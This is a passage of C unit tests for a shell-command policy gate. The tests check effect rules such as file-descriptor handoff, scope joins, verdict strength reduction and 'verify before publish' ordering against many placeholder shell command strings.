        "JOB_ALL=C JOB_COLLATE=beta join_rows",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 168);
  sg_effect_rule_t paired = rule;
  paired.first.environment_precedence = "OUT_ALL:OUT_COLLATE";
  paired.first.environment_precedence_length =
      sizeof("OUT_ALL:OUT_COLLATE") - 1u;
  paired.second = (sg_effect_clause_t){
      .kind = SG_EFFECT_COMMAND_ENV_PRECEDENCE,
      .owner_policy = join,
      .environment_precedence = "IN_ALL:IN_COLLATE",
      .environment_precedence_length = sizeof("IN_ALL:IN_COLLATE") - 1u,
  };
  CHECK(sg_gate_set_effect_rules(gate, &paired, 1) == SG_OK);
  check(gate, "OUT_ALL= OUT_COLLATE=C sort_rows | IN_ALL=C join_rows",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "OUT_ALL= OUT_COLLATE=C sort_rows | IN_ALL= IN_COLLATE=POSIX join_rows",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 164);
  check(gate, "OUT_ALL=C sort_rows | IN_COLLATE=C join_rows", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 164);
  check(gate, "OUT_ALL=C sort_rows >also.log | IN_ALL=POSIX join_rows",
        SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t reverse[2] = {paired, paired};
  reverse[0].second.environment_precedence = "OUT_ALL:OUT_COLLATE";
  reverse[0].second.environment_precedence_length =
      sizeof("OUT_ALL:OUT_COLLATE") - 1u;
  reverse[1].id = 165;
  reverse[1].second.environment_precedence = "OUT_COLLATE:OUT_ALL";
  reverse[1].second.environment_precedence_length =
      sizeof("OUT_COLLATE:OUT_ALL") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, reverse, 2) == SG_OK);
  check(gate, "OUT_ALL=C sort_rows | OUT_ALL=C OUT_COLLATE=POSIX join_rows",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 165);
  reverse[0].second.environment_precedence = "OUT_ALL:OUT_COLLATE:EXTRA";
  reverse[0].second.environment_precedence_length =
      sizeof("OUT_ALL:OUT_COLLATE:EXTRA") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, reverse, 1) == SG_ERR_INVALID);
  char equivalent[] = "12:1:C,5:POSIX,,4:1:X,,";
  paired.pipe_environment_classes =
      (sg_effect_operand_bytes_t){equivalent, sizeof equivalent - 1u};
  CHECK(sg_gate_set_effect_rules(gate, &paired, 1) == SG_OK);
  equivalent[5] = 'Z'; /* Installed plans own their configuration. */
  check(gate, "OUT_ALL=C sort_rows | IN_ALL=POSIX join_rows",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "OUT_ALL=C sort_rows | IN_ALL=X join_rows", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 164);
  check(gate, "OUT_ALL=outside sort_rows | IN_ALL=outside join_rows",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 164);
  check(gate, "OUT_ALL=C sort_rows | IN_COLLATE=POSIX join_rows",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 164);
  static const char split_classes[] = "4:1:C,,8:5:POSIX,,";
  equivalent[5] = 'C';
  sg_effect_rule_t classes[] = {paired, paired};
  classes[1].id = 165;
  classes[1].pipe_environment_classes =
      (sg_effect_operand_bytes_t){split_classes, sizeof split_classes - 1u};
  CHECK(sg_gate_set_effect_rules(gate, classes, 2) == SG_OK);
  check(gate, "OUT_ALL=C sort_rows | IN_ALL=POSIX join_rows", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 165);
  static const char repeated[] = "4:1:C,,4:1:C,,";
  paired.pipe_environment_classes =
      (sg_effect_operand_bytes_t){repeated, sizeof repeated - 1u};
  CHECK(sg_gate_set_effect_rules(gate, &paired, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(join);
  st_policy_free(sort);
  st_policy_free(commands);
}

static void test_aux_fd_handoff(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("exec");
  add_command_pattern(commands, "inspect");
  add_command_pattern(commands, "other");
  add_command_pattern(commands, "cd /other");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "exit");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *recipient = command_policy("inspect");
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_fds = true;

  const char live[] = "exec 3<fixture && inspect";
  sg_effect_rule_t rule = {
      .id = 127,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_AUX_FD_HAS_FILE,
                .path = "/project/fixture",
                .path_length = sizeof("/project/fixture") - 1,
                .owner_policy = recipient},
      .action = SG_EFFECT_DENY_IF,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_result_t handoff = check_with_limits(
      gate, live, &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 127);
  CHECK(handoff.first_edge == UINT32_MAX);
  CHECK(graph.nodes[handoff.first_owner].type == SHELL_NODE_CMD);
  CHECK(shell_dep_graph_validate(&graph).valid);
  /* The inherited capability is visible without inventing a read on fd 3. */
  for (uint32_t i = 0; i < graph.edge_count; ++i) {
    const shell_dep_edge_t *edge = &graph.edges[i];
    CHECK(!(edge->type == SHELL_EDGE_READ && edge->to == handoff.first_owner &&
            edge->target_fd == 3));
  }
  check_with_limits(gate, "( inspect ) 3<fixture", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 127);
  check_with_limits(gate, "( inspect 3<other ) 3<fixture", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( inspect 3<fixture 3<&- )", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "( other ) 3<fixture; inspect", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "exec 3<fixture && exec 3<&- && inspect", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "exec 3<other && inspect", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "exec 9>fixture && inspect", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 127);
  check_with_limits(gate, "exec 3<fixture && inspect 3<other", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "exec 3<fixture && other", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CASE) == SG_OK);
  static const char *compound_handoffs[] = {
      "exec 3<fixture && { inspect; }",
      "{ inspect; } 3<fixture",
      "if exec 3<fixture; then { inspect; }; fi",
      "if other; then other; elif exec 3<fixture; then inspect; fi",
      "{ { cd /other && inspect; }; } 3<fixture",
      "exec 3<fixture && case build in build) inspect;; esac",
      "case build in build) inspect;; esac 3<fixture",
      "case build in build) { cd /other && inspect; };; esac 3<fixture",
      "case \"$mode\" in a) exec 3<fixture && inspect;; *) other;; esac",
      "case \"$mode\" in a) other;; *) inspect;; esac 9>fixture",
      "case a in a) exec 3<fixture || exit;& b) inspect;; esac",
      "case a in a) exec 3<fixture || exit;;& a) inspect;; esac",
      "case a in a) exec 3<fixture || exit;;& b) exec 3<&-;; "
      "c) ;; a) inspect;; esac",
      "case a in a) exec 3<fixture || exit;;& b) { exec 3<&-; };; "
      "a) { inspect; };; esac",
      "case a in a) exec 3<fixture || exit;;& b) exec 3<&-;; "
      "a) other;;& c) exec 3<&-;; a) { inspect; };; esac",
  };
  for (size_t i = 0; i < sizeof compound_handoffs / sizeof *compound_handoffs;
       ++i) {
    sg_effect_result_t result =
        check_with_limits(gate, compound_handoffs[i], &limits, SG_EFFECT_MATCH,
                          SG_VERDICT_DENY, 127);
    CHECK(result.first_edge == UINT32_MAX);
    CHECK(shell_dep_graph_validate(&graph).valid);
    for (uint32_t j = 0; j < graph.edge_count; ++j) {
      const shell_dep_edge_t *edge = &graph.edges[j];
      CHECK(!(edge->type == SHELL_EDGE_READ && edge->to == result.first_owner &&
              edge->target_fd == 3));
    }
  }
  check_with_limits(gate, "{ other; } 3<fixture; inspect", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ inspect 3<&-; } 3<fixture", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ inspect 3<other; } 3<fixture", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);

  const char changed_cwd[] = "exec 3<fixture && cd /other && inspect";
  const char reopened[] =
      "exec 3<fixture && cd /other && exec 3<&- && exec 3<fixture && inspect";
  check_with_limits(gate, changed_cwd, &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 127);
  rule.first.path = "/other/fixture";
  rule.first.path_length = sizeof("/other/fixture") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, changed_cwd, &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, reopened, &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY,
                    127);
  rule.first.path = "/project/fixture";
  rule.first.path_length = sizeof("/project/fixture") - 1;

  rule.first.kind = SG_EFFECT_AUX_FD_LACKS_FILE;
  rule.action = SG_EFFECT_REQUIRE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, live, &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 127);
  check_with_limits(gate, "exec 3<fixture && exec 3<&- && inspect", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "exec 3<other && inspect", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "inspect", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "exec 3<fixture && { inspect; }", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 127);
  check_with_limits(gate, "{ other; } 3<fixture; inspect", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ inspect 3<&-; } 3<fixture", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  static const char *isolated_cases[] = {
      "case build in build) other;; esac 3<fixture; inspect",
      "case build in build) inspect 3<&-;; esac 3<fixture",
      "case build in build) inspect 3<other;; esac 3<fixture",
      "exec 3<fixture && case a in a) exec 3<&-;& b) inspect;; esac",
      "exec 3<fixture && case a in a) exec 3<other || exit;;& "
      "a) inspect;; esac",
      "exec 3<fixture && case a in a) exec 3<&-;;& b) exec 3<fixture;; "
      "a) inspect;; esac",
      "case a in a) false;;& b) exec 3<fixture;; a) inspect;; esac",
      "exec 3<fixture && case a in a) other;;& b) other;; "
      "a) exec 3<&-;;& c) exec 3<fixture;; a) inspect;; esac",
      "case build in other) exec 3<fixture;; build) inspect;; esac",
      "case \"$mode\" in a) exec 3<fixture;; *) inspect;; esac",
      ("exec 3<fixture && case a in a) exec 3<&- "
       "&& false;& b) ;; esac && inspect"),
  };
  for (size_t i = 0; i < sizeof isolated_cases / sizeof *isolated_cases; ++i)
    check_with_limits(gate, isolated_cases[i], &limits, SG_EFFECT_NO_MATCH, 0,
                      0);
  static const char *uncertain[] = {
      "if other; then exec 3<fixture; else exec 3<other; fi; inspect",
      "case \"$mode\" in a) exec 3<fixture;; *) exec 3<other;; esac; inspect",
      "exec 3<fixture && case a in a) inspect;; esac | other",
      "exec 3<fixture && case a in a) inspect;; esac &",
      "exec 3<fixture && { inspect; } | other",
      "exec 3<fixture && { inspect | other; }",
      "exec 3<fixture && { other | inspect; }",
      "exec 3<fixture && { inspect; } &",
      "exec 3<fixture && time { inspect; }",
  };
  for (size_t i = 0; i < sizeof uncertain / sizeof *uncertain; ++i)
    check_with_limits(gate, uncertain[i], &limits, SG_EFFECT_UNKNOWN,
                      SG_VERDICT_DENY, 127);

  check_with_limits(gate, "exec 3<fixture && (case a in a) inspect;; esac)",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 127);
  check_with_limits(gate, "exec 3<fixture && ( { inspect; }; )", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 127);

  /* The ordinary borrowed graph has no requested launch evidence. */
  CHECK(shell_dep_graph_parse("inspect", sizeof("inspect") - 1, "/project",
                              NULL, &graph) == SHELL_DEP_OK);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &handoff) ==
        SG_OK);
  CHECK(handoff.status == SG_EFFECT_UNKNOWN && handoff.rule_id == 127 &&
        handoff.verdict == SG_VERDICT_DENY);

  rule.first.path = NULL;
  rule.first.path_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  check_with_limits(gate, live, &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 127);
  sg_gate_free(gate);
  st_policy_free(recipient);
  st_policy_free(commands);
}

static void test_scope_join(sg_gate_t *gate) {
  st_policy_t *extension = command_policy("extension");
  sg_effect_rule_t rule = {
      .id = 112,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_FILE_READ,
                .path = "/project/private",
                .path_length = sizeof("/project/private") - 1},
      .second = {.kind = SG_EFFECT_COMMAND, .owner_policy = extension},
      .join = SG_EFFECT_JOIN_SCOPE,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "cat <private; extension", SG_EFFECT_MATCH, SG_VERDICT_DENY, 112);
  check(gate, "extension; cat <private", SG_EFFECT_MATCH, SG_VERDICT_DENY, 112);
  check(gate, "if probe; then cat <private; else extension; fi",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 112);
  /* Scope is intentionally about represented facts. The graph preserves
   * lexical CMD nodes even in a proven dead branch; no byte route is
   * invented for a dead read. */
  check(gate, "if true; then cat <private; else extension; fi", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 112);
  check(gate, "if false; then cat <private; else extension; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cat <public; extension", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cat <private; echo extension", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cat <\"$input\"; extension", SG_EFFECT_UNKNOWN,
        SG_VERDICT_REVIEW, 112);

  rule.join |= SG_EFFECT_JOIN_OWNER;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.join = SG_EFFECT_JOIN_SCOPE;
  rule.first = rule.second;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "extension", SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t pair = check(gate, "extension; extension", SG_EFFECT_MATCH,
                                  SG_VERDICT_DENY, 112);
  CHECK(pair.first_owner != pair.second_owner &&
        pair.first_edge == UINT32_MAX && pair.second_edge == UINT32_MAX);

  st_policy_t *either = command_policy("extension");
  add_command_pattern(either, "renderer");
  rule.first.owner_policy = either;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "extension; renderer", SG_EFFECT_MATCH, SG_VERDICT_DENY, 112);
  check(gate, "renderer; extension", SG_EFFECT_MATCH, SG_VERDICT_DENY, 112);
  CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
  st_policy_free(either);
  st_policy_free(extension);
}

static int strength(sg_effect_result_t effect) {
  if (effect.status == SG_EFFECT_NO_MATCH)
    return 0;
  if (effect.verdict == SG_VERDICT_REVIEW)
    return 1;
  if (effect.verdict == SG_VERDICT_DENY)
    return 2;
  CHECK(effect.verdict == SG_VERDICT_DENY_ESCALATE);
  return 3;
}

static void test_reduction(sg_gate_t *gate) {
  const sg_effect_rule_t rules[] = {
      {.id = 1,
       .first = {.kind = SG_EFFECT_FILE_OUTPUT},
       .outcome = SG_VERDICT_REVIEW},
      {.id = 2,
       .first = {.kind = SG_EFFECT_FILE_OUTPUT,
                 .path = "/project/a",
                 .path_length = 10},
       .outcome = SG_VERDICT_DENY},
      {.id = 3,
       .first = {.kind = SG_EFFECT_FILE_READ,
                 .path = "/project/b",
                 .path_length = 10},
       .outcome = SG_VERDICT_DENY_ESCALATE},
  };
  const char *inputs[] = {
      "echo x",    "echo x >other",       "echo x >a",
      "cat <b >a", "cat <b >\"$target\"", "echo x >\"$target\""};
  for (size_t i = 0; i < sizeof(inputs) / sizeof(*inputs); ++i) {
    const char *src = inputs[i];
    CHECK(shell_dep_graph_parse(src, strlen(src), "/project", NULL, &graph) ==
          SHELL_DEP_OK);
    int expected = 0;
    for (size_t j = 0; j < 3; ++j) {
      sg_effect_result_t individual;
      CHECK(sg_gate_set_effect_rules(gate, &rules[j], 1) == SG_OK);
      CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &individual) ==
            SG_OK);
      int rank = strength(individual);
      if (rank > expected)
        expected = rank;
    }
    sg_effect_result_t together;
    CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
    CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &together) ==
          SG_OK);
    CHECK(strength(together) == expected);
  }
}

static void test_prior_command_key(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("publish_job *");
  add_command_pattern(commands, "verify_job *");
  add_command_pattern(commands, "publish_job * *");
  add_command_pattern(commands, "verify_job * *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "exit 0");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  st_policy_t *target = command_policy("publish_job *");
  add_command_pattern(target, "publish_job * *");
  st_policy_t *verifier = command_policy("verify_job *");
  add_command_pattern(verifier, "verify_job * *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t consume = {
      .shape_policy = target,
      .command = OPERAND_TEXT("publish_job"),
      .argument = 1,
  };
  sg_effect_operand_model_t produce = {
      .shape_policy = verifier,
      .command = OPERAND_TEXT("verify_job"),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 941,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
      .first = {.kind = SG_EFFECT_COMMAND_KEY,
                .owner_policy = target,
                .operand_model = &consume},
      .second = {.kind = SG_EFFECT_COMMAND_KEY,
                 .owner_policy = verifier,
                 .operand_model = &produce},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "verify_job 7 && publish_job 7", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job 7 && publish_job 8", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 941);
  check(gate, "verify_job 7", SG_EFFECT_NO_MATCH, 0, 0);
  const char missing[] = "publish_job 7";
  sg_effect_result_t proof =
      check(gate, missing, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 941);
  CHECK(graph.nodes[proof.first_owner].cmd.tokens[0] == missing);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 941);
  check(gate, "verify_job 7; publish_job 7", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        941);
  check(gate, "verify_job 7 || publish_job 7", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 941);
  check(gate, "! verify_job 7 || publish_job 7", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! verify_job 7 && publish_job 7", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 941);
  check(gate, "publish_job 7; verify_job 7", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        941);
  check(gate,
        "if probe; then verify_job 7; else verify_job 7; fi && "
        "publish_job 7",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then verify_job 7; else verify_job 8; fi && "
        "publish_job 7",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 941);
  check(gate,
        "if probe; then verify_job 7 || exit 0; else exit 0; fi; "
        "publish_job 7",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && publish_job A && verify_job B && publish_job B",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && publish_job A && publish_job B && verify_job B",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 941);
  check(gate,
        "if probe; then verify_job A && publish_job A; "
        "else verify_job B && publish_job B; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then verify_job A && publish_job B; "
        "else verify_job B && publish_job A; fi",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 941);
  check(gate, "verify_job 7 >result && publish_job 7", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "verify_job 7 >result || publish_job 7", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 941);
  check(gate, "verify_job 7 >result && ! false && publish_job 7",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job 'run 1' && publish_job run\\ 1", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "verify_job A && publish_job ./A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 941);
  check(gate, "verify_job A && publish_job a", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 941);
  check(gate, "verify_job \"$unknown\" && publish_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 941);
  check(gate, "verify_job A && publish_job \"$unknown\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 941);
  check(gate, "exit 0; publish_job \"$unknown\"", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A | publish_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 941);
  check(gate, "verify_job A | probe", SG_EFFECT_NO_MATCH, 0, 0);
  produce.operand_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("check=");
  consume.operand_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("job=");
  produce.unresolved_prefix =
      (sg_effect_operand_bytes_t)OPERAND_TEXT("check=?");
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "verify_job check=7 && publish_job job=7", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "verify_job check=7 && publish_job job=8", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 941);
  check(gate, "verify_job 'check=?' && publish_job 'job=?'", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 941);
  produce.operand_prefix = produce.unresolved_prefix = consume.operand_prefix =
      (sg_effect_operand_bytes_t){0};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  produce.argument = 0;
  produce.from_end = true;
  consume.argument = 2;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "verify_job checked A && publish_job release A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job checked A && publish_job release B",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 941);
  produce.from_end = false;
  consume.argument = produce.argument = 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_rule_t invalid = rule;
  invalid.join = SG_EFFECT_JOIN_SCOPE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second =
      (sg_effect_clause_t){.kind = SG_EFFECT_COMMAND, .owner_policy = verifier};
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second.operand_model = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check(gate, "verify_job 7 && publish_job 8", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 941);
  /* A later rule with a distinct key slot needs its own proof. */
  static sg_effect_rule_t rules[5000];
  for (size_t j = 0; j < sizeof rules / sizeof *rules; ++j) {
    rules[j] = rule;
    rules[j].id = 15000u + j;
  }
  sg_effect_operand_model_t other = consume;
  other.argument = 2;
  rules[4999].first.operand_model = &other;
  CHECK(sg_gate_set_effect_rules(gate, rules, 5000) == SG_OK);
  check(gate, "verify_job 7 && publish_job 7 7", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job 7 && publish_job 7 8", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 19999);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 19999);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  /* Prior success is not file freshness or a guarantee about tool
   * output. Another attempt does not erase the prior successful one. */
  check(gate, "verify_job A && { verify_job A || probe; publish_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && probe >out && publish_job A", SG_EFFECT_NO_MATCH,
        0, 0);
  sg_effect_operand_model_t signed_key = {
      .shape_policy = verifier,
      .command = OPERAND_TEXT("verify_job"),
      .argument = 1,
      .key_suffix = OPERAND_TEXT(".sig"),
      .strip_key_suffix = true,
  };
  rule.second = (sg_effect_clause_t){.kind = SG_EFFECT_COMMAND_KEY,
                                     .owner_policy = verifier,
                                     .operand_model = &signed_key};
  rule.first.operand_model = &consume;
  consume.argument = 1;
  consume.from_end = false;
  consume.operand_prefix = (sg_effect_operand_bytes_t){0};
  consume.unresolved_prefix = (sg_effect_operand_bytes_t){0};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "verify_job report.sig && publish_job report", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "verify_job report && publish_job report", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 941);
  check(gate, "verify_job other.sig && publish_job report", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 941);
  sg_gate_free(gate);
  st_policy_free(verifier);
  st_policy_free(target);
  st_policy_free(commands);
}

static void test_keyed_verification_reset(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("publish_job *");
  add_command_pattern(commands, "verify_job *");
  add_command_pattern(commands, "revise_job *");
  add_command_pattern(commands, "revise_job * *");
  add_command_pattern(commands, "cd /project/other");
  add_command_pattern(commands, "cd ./other");
  add_command_pattern(commands, "cd ../project/other");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "exit 0");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "true A");
  add_command_pattern(commands, "false");
  st_policy_t *target = command_policy("publish_job *");
  st_policy_t *verifier = command_policy("verify_job *");
  st_policy_t *revision = command_policy("revise_job *");
  add_command_pattern(revision, "revise_job * *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  const sg_effect_operand_model_t consume = {
      .shape_policy = target,
      .command = OPERAND_TEXT("publish_job"),
      .argument = 1,
  };
  const sg_effect_operand_model_t produce = {
      .shape_policy = verifier,
      .command = OPERAND_TEXT("verify_job"),
      .argument = 1,
  };
  sg_effect_operand_model_t amend = {
      .shape_policy = revision,
      .command = OPERAND_TEXT("revise_job"),
      .argument = 1,
  };
  sg_effect_clause_t reset = {
      .kind = SG_EFFECT_COMMAND_KEY,
      .owner_policy = revision,
      .operand_model = &amend,
  };
  sg_effect_rule_t rule = {
      .id = 942,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
      .first = {.kind = SG_EFFECT_COMMAND_KEY,
                .owner_policy = target,
                .operand_model = &consume},
      .second = {.kind = SG_EFFECT_COMMAND_KEY,
                 .owner_policy = verifier,
                 .operand_model = &produce},
      .invalidator = &reset,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "verify_job A && publish_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && revise_job A && publish_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 942);
  check(gate, "verify_job A && revise_job B && publish_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && revise_job a && publish_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && { revise_job B; publish_job A; publish_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && { revise_job \"$key\"; publish_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(
      gate,
      "verify_job A && { revise_job A; if probe; then verify_job A || exit 0; "
      "else verify_job B; fi; publish_job A; }",
      SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate, "verify_job A && revise_job ./A && publish_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "revise_job A; verify_job A && publish_job A", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate,
        "verify_job A && { revise_job A; verify_job A && publish_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify_job A && { revise_job A; verify_job A; publish_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 942);
  check(gate, "verify_job A && { revise_job A || publish_job A; }",
